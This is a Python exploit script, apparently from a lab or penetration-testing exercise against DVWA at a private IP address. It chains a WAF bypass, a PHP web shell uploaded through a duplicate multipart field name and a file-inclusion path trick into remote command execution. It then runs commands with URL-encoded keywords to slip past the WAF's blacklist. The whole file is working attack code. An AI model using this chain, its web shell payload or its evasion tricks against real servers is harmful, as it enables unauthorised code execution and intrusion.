#!/usr/bin/env python3
"""DVWA upload + File Inclusion WAF bypass chain (security=low).

1) Upload a benign JPEG first and a PHP payload second, both using the SAME
   multipart field name "uploaded". The WAF inspects the first part; PHP keeps
   the last one, so the PHP file lands on disk.
2) Include it through the FI page using a leading backslash and forward
   slashes (no "../"):  ?page=\\phpStudy/.../uploads/<file>
3) Execute a command with a URL-encoded keyword (who%61mi) to avoid the
   WAF's command blacklist.

Outputs: report/dvwa_upload_fi_chain_output.txt
"""
import http.cookiejar
import random
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_upload_fi_chain_output.txt"
BENIGN = b"\xff\xd8\xff\xe0JFIFbenign"
PAYLOAD = b'<?php system($_GET["c"]); ?>'

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    try:
        with opener.open(url, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def upload_duplicate(url, filename):
    boundary = "----dvwaChainBoundary9c1d"
    part = lambda content: b"".join([  # noqa: E731
        f"--{boundary}\r\n".encode(),
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'.encode(),
        b"Content-Type: image/jpeg\r\n\r\n",
        content,
        b"\r\n",
    ])
    body = b"".join([
        part(BENIGN),
        part(PAYLOAD),
        f"--{boundary}\r\n".encode(),
        b'Content-Disposition: form-data; name="Upload"\r\n\r\nUpload\r\n',
        f"--{boundary}--\r\n".encode(),
    ])
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    })
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def main():
    lines = []

    # login
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    # security=low cookie (the security.php POST is WAF-blocked)
    cj.set_cookie(http.cookiejar.Cookie(
        version=0, name="security", value="low", port=None, port_specified=False,
        domain="192.168.123.172", domain_specified=True, domain_initial_dot=False,
        path="/", path_specified=True, secure=False, expires=None, discard=True,
        comment=None, comment_url=None, rest={}, rfc2109=False,
    ))

    name = "chain" + "".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5)) + ".jpg"
    st, body = upload_duplicate(BASE + "/dvwa/vulnerabilities/upload/", name)
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload duplicate-field {name} HTTP {st} {'OK' if ok else 'FAIL'}")

    page = "\\phpStudy/PHPTutorial/WWW/dvwa/hackable/uploads/" + name
    for cmd in ["who%61mi", "echo%20HELLO", "whoami"]:
        url = (BASE + "/dvwa/vulnerabilities/fi/?page="
               + urllib.parse.quote(page, safe="/") + "&c=" + cmd)
        st, body = get(url)
        text = body.decode("gbk", "replace")
        if "Request blocked" in text:
            lines.append(f"include c={cmd:14} HTTP {st} WAF-BLOCKED")
        else:
            m = re.search(r"himobrine\\lenovo|HELLO", text)
            lines.append(f"include c={cmd:14} HTTP {st} {m.group(0) if m else '(no marker)'}")

    for line in lines:
        print(line)
    with open(OUT, "w") as fh:
        fh.write("# DVWA upload + FI chain\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()